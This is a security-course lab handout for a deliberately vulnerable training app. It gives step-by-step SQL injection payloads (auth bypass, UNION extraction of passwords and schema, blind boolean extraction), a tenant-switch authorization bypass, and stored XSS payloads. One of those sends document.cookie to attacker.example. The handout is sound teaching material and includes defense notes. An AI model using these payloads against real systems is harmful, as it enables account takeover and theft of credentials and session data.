# Day 2 — SQL Injection, Authorization, and Stored XSS

**Lab:** `http://<instructor-ip>:5000/` (or the public tunnel URL)
**Time:** ~3 hours
**Scope:** this lab only. No real credentials, no external targets, no DoS.

> Today stays on `/verifylogin` and `/notes`. Do **not** use `/materials`,
> `/tools/ping`, `/tools/fetch`, or `/preferences` — those are Day 3 and include
> **real** command execution.

---

## 1. What you will be able to do

By the end of today you can:

- Explain how string-concatenated SQL turns user input into query logic.
- Bypass authentication with `' OR '1'='1' --` and `admin' --`.
- Read data you should not see with `UNION SELECT` (password and schema exfil).
- Explain why a tenant id (`cid`) must be checked server-side, not trusted.
- Store and trigger XSS, and explain why `|safe` is dangerous.
- Chain a tenant switch with stored XSS to cross a portal boundary.
- Write each finding as **source → sink → missing check → impact → fix**.

---

## 2. Recap and access

Day 1 accounts still work. Normal login: `100001` / `Password123!`.

| Username | Password | Notes |
|---|---|---|
| `100001` | `Password123!` | portal-a, passes the 6-digit rule |
| `100002` | `Password123!` | portal-b, passes the 6-digit rule |
| `alice` | `Password123!` | portal-a, 5 chars — blocked by the UI only |
| `bob` | `Password123!` | portal-b |
| `admin` | `Adm1nPass!` | admin |
| `demo` | `123456` | leaked in page source |

You already know from Day 1 that the 6-digit rule is client-side (VULN 1). That
is how you reach the SQL sink with `username=alice` or an injection payload
instead of a 6-digit ID.

**Burp reminder:** Intercept on, log in once, send the `POST /verifylogin` to
**Repeater**, then edit the **Params** tab. Params URL-encodes quotes and spaces
for you. Keep **Follow redirects** on, or send a manual `GET /dashboard` with the
same session cookie.

---

## 3. How the vulnerable query is built

`app.py:81-83`:

```python
q = ("SELECT * FROM users WHERE username = '" + username +
     "' AND password_hash = '" + password + "'")
row = db.execute(q).fetchone()
```

The server does not validate `username` (`app.py:71-84` has no format check) and
does not parameterize the query. Whatever you type becomes SQL syntax.

Base query shape:

```sql
SELECT * FROM users WHERE username = '<username>' AND password_hash = '<password>'
```

Your goal in every payload is to make the `WHERE` clause true or to append a
second `SELECT`.

The `users` table has **five** columns, in this order:

```text
id, username, password_hash, role, portal_id
```

`UNION` payloads must also return five columns. The dashboard prints the
`username` column, so put stolen data in **column 2**.

> Wrong quotes give you a `500` (unhandled `sqlite3.OperationalError`). A `500`
> instead of `401` is itself proof the input reached the SQL parser.

---

## 4. Exercises

### Exercise 1 — Authentication bypass with `admin' --` (20 min)

`--` starts an SQL comment, so the password check disappears.

**Repeater → Params:**

| Field | Value |
|---|---|
| `username` | `admin' -- ` (note the trailing space) |
| `password` | `x` |
| `csrf`, `redirect`, `cid` | leave as-is or empty |

Raw body:

```http
username=admin%27+--+&password=x&csrf=&redirect=&cid=&submit=Login
```

Expected:

```http
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=...
```

Then send `GET /dashboard` in the same Repeater tab.

**Expected body:** `Welcome, admin` and `Admin · portal-a`.

**Finding (VULN 3, A05):** authentication bypass via SQLi.

---

### Exercise 2 — Log in as the first user with `' OR '1'='1' --` (15 min)

| Field | Value |
|---|---|
| `username` | `' OR '1'='1' -- ` |
| `password` | `x` |

The clause becomes true for the first row returned by SQLite.

**Expected:** `302` to `/dashboard`; `GET /dashboard` shows `Welcome, alice`
(the first seeded user).

**Question:** which user would you get if you reordered the table?

**Finding (VULN 3, A05):** the query returns rows without any credential match.

---

### Exercise 3 — Exfiltrate the admin password with `UNION SELECT` (25 min)

Because the dashboard prints `session["username"]`, put the stolen value in the
`username` column.

| Field | Value |
|---|---|
| `username` | `' UNION SELECT 1, password_hash, 'x', 'student', 1 FROM users WHERE username='admin' -- ` |
| `password` | `x` |

Column mapping:

| Position | Value | Meaning |
|---|---|---|
| 1 | `1` | `id` |
| 2 | `password_hash` | gets printed as the username |
| 3 | `'x'` | password |
| 4 | `'student'` | role |
| 5 | `1` | portal_id |

**Expected:** `302` to `/dashboard`; the page shows `Welcome, Adm1nPass!`.

That value is the admin's password from the database — proof of a full read
primitive, not just a bypass.

**Findings (VULN 3 + VULN 7, A05/A04):** SQLi data exfiltration; passwords stored
in plaintext so the stolen hash is immediately usable.

---

### Exercise 4 — Enumerate the schema and other users (20 min)

Tables are listed in `sqlite_master`.

| Goal | `username` payload |
|---|---|
| First table name | `' UNION SELECT 1, name, 'x', 'student', 1 FROM sqlite_master -- ` |
| Only tables | `' UNION SELECT 1, name, 'x', 'student', 1 FROM sqlite_master WHERE type='table' -- ` |
| Next row | add `LIMIT 1 OFFSET 1` (then `OFFSET 2`, …) |
| Table DDL | `' UNION SELECT 1, sql, 'x', 'student', 1 FROM sqlite_master WHERE name='users' -- ` |
| Second user's password | `' UNION SELECT 1, username || ':' || password_hash, 'x', 'student', 1 FROM users LIMIT 1 OFFSET 0 -- ` |

Use `sqlite_master.sql` to confirm column order before writing a `UNION`.

**Question:** how many `UNION` columns does this query need? Why five?

**Finding (VULN 3, A05):** schema and credential disclosure.

---

### Exercise 5 — Blind/boolean injection (stretch, 20 min)

You do not always need the `UNION` output. The login itself can answer yes/no.

| Field | Value |
|---|---|
| `username` | `admin' AND SUBSTR((SELECT password_hash FROM users WHERE username='admin'),1,1)='A' -- ` |
| `password` | `x` |

- If the first character is `A`, you get `302` to `/dashboard`.
- If not, you get `401 Invalid credentials`.

Automate it character by character (Burp Intruder with a payload list
`A–Z a–z 0–9 ! @ # …`) and rebuild the password. `LENGTH(...)`,
`SUBSTR(...,n,1)`, and a comparison operator are enough.

**Finding (VULN 3, A05):** blind SQLi — no error output needed.

---

### Exercise 6 — Tenant switch / broken object-level authorization (20 min)

Log in as `100001` (portal-a) with `cid=2`:

```http
username=100001&password=Password123!&redirect=&cid=2&csrf=&submit=Login
```

Sink: `app.py:95-97` — `session["portal_id"] = cid` with no membership check.
The user's real `portal_id` comes from the DB row at `app.py:91`, but the
request value overwrites it.

**Expected:** `302` to `/dashboard`; the dashboard shows
`Student · portal-b`, `Portal portal-b (id 2)`, and portal-b courses.

Try `cid=1`, `cid=2`, `cid=999`.

**Expected for `999`:** the portal lookup returns nothing and the page shows
`unknown` — still no authorization error.

**Finding (VULN 5, A01/CWE-639):** tenant isolation can be selected by the client.

> This is an IDOR-style authorization gap, not just a display bug: `/notes` and
> `/materials` scope their data by the same `session["portal_id"]`.

---

### Exercise 7 — Stored XSS on `/notes` (30 min)

The insert is parameterized (`app.py:137-141`), but the render is not:

```jinja
<div class="note-body">{{ n["body"]|safe }}</div>
```

(`templates/notes.html:28`) — `|safe` disables Jinja auto-escaping.

**Step 1:** log in as `100001` and open `/notes`.

**Step 2:** post a note (form, or Repeater):

```http
POST /notes HTTP/1.1
Host: <lab-host>:5000
Content-Type: application/x-www-form-urlencoded
Cookie: session=<your session>

body=<script>alert(document.domain)</script>
```

Burp's **Params** tab URL-encodes the body for you; the raw line above is shown
unescaped for readability.

**Step 3:** `GET /notes` in the same session.

**Expected:** an alert showing the lab host. The note is stored in SQLite and
rendered unescaped for **every** student in that portal.

Safer proof payloads for a shared lab:

```html
<img src=x onerror=alert(document.domain)>
<script>alert('xss:'+document.domain)</script>
<script>fetch('/logout')</script>
<script>document.location='https://attacker.example/?c='+encodeURIComponent(document.cookie)</script>
```

**What runs:** `session` is `HttpOnly` (not readable from JS), but `lab_csrf` is
JS-readable and is sent in the login body — this is why the client-generated
token in VULN 4 is worthless.

**Finding (VULN 13, A05/CWE-79):** stored XSS with a shared, per-portal blast
radius.

> Etiquette: on the shared lab use `alert(...)` only. Do not deface other
> students' pages, do not auto-submit forms, do not redirect the class.

---

### Exercise 8 — Chain: cross-tenant XSS (20 min)

1. Log in as `100002` (or `100001` with `cid=2`) so your session is on portal-b.
2. Post a note on portal-b with the XSS payload.
3. Log out, log back in as `100001` with `cid=2`.
4. Open `/notes`.

**Expected:** you see (and run) portal-b's note while logged in as a portal-a
user.

**Finding (VULN 5 + VULN 13, A01/A05):** broken tenant authorization turns a
same-portal XSS into a cross-tenant attack.

---

## 5. Report template

Submit one finding using:

```
Title:
OWASP 2025:
Endpoint:
Request:        (method, URL, headers, body)
Response:       (status, key headers/body)
Handler:        (file:line)
Missing check:  (file:line or description)
Impact:         (one sentence)
Fix:            (one line)
Payload:        (exact input used)
```

Example:

```
Title: SQL injection authentication bypass
OWASP 2025: A05 Injection
Endpoint: POST /verifylogin
Request: username=admin' -- &password=x&csrf=&redirect=&cid=
Response: 302 Location: /dashboard; GET /dashboard -> Welcome, admin
Handler: app.py:81-83
Missing check: username/password concatenated into SQL instead of ? placeholders
Impact: unauthenticated attacker becomes admin and can read the whole DB.
Fix: use a parameterized query: db.execute("... WHERE username=? AND password_hash=?", (username, password))
Payload: admin' --
```

---

## 6. OWASP Top 10:2025 (today's findings)

| Finding | Category | CWE |
|---|---|---|
| SQLi auth bypass / UNION exfil | A05 Injection | CWE-89 |
| Tenant `cid` switch (IDOR) | A01 Broken Access Control | CWE-639 |
| Stored XSS on `/notes` | A05 Injection | CWE-79 |
| Plaintext passwords (exfiltrated) | A04 Cryptographic Failures | CWE-256 |
| Verbose SQL/path errors | A10 Mishandling of Exceptional Conditions | CWE-209 |

---

## 7. Defense notes (write these in your report)

- **SQLi:** parameterized queries / prepared statements. Never build SQL with
  `+`; do not rely on client-side validation or blacklists.
- **Tenant authz:** load `portal_id` from the authenticated user's DB row and
  never accept a tenant from the request. If a tenant id is accepted, verify
  membership server-side (`SELECT 1 FROM memberships WHERE user_id=? AND portal_id=?`).
- **XSS:** keep Jinja auto-escaping on; remove `|safe` for user content. If HTML
  is required, sanitize with an allowlist. Add CSP.
- **Passwords:** store a slow salted hash (Argon2id/bcrypt), never plaintext.
- **Errors:** return a generic message and log details server-side (A10).

---

## 8. Rules

- Burp **Scope** = lab host only.
- Shared lab: do not wipe the DB, do not modify other students' notes, do not
  use destructive XSS.
- Keep payloads non-destructive: `alert`, `SELECT`, read-only `UNION`.
- Do **not** use `/tools/ping`, `/tools/fetch`, or `/preferences` today.

---

## 9. Next session

Path traversal/LFI/RFI, OS command injection, SSRF against the internal service
on `127.0.0.1:5001`, and insecure deserialization in the `prefs` cookie. Those
include **real RCE** — the lab must be in Docker/VM.
